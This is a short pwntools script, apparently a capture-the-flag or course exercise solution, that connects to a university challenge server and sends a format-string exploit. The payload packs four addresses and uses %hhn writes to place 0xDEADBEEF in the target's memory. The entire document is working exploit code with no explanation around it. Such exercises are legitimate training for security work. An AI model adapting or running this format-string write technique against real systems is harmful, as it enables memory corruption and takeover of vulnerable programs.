from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25196

io = remote(HOST, PORT)

payload  = p32(0x0804c046)  # AD
payload += p32(0x0804c045)  # BE
payload += p32(0x0804c047)  # DE
payload += p32(0x0804c044)  # EF

payload += b"%157c%7$hhn"
payload += b"%17c%8$hhn"
payload += b"%32c%9$hhn"
payload += b"%17c%10$hhn"


io.sendline(payload)

response = io.recvall().decode("latin-1")

print(response)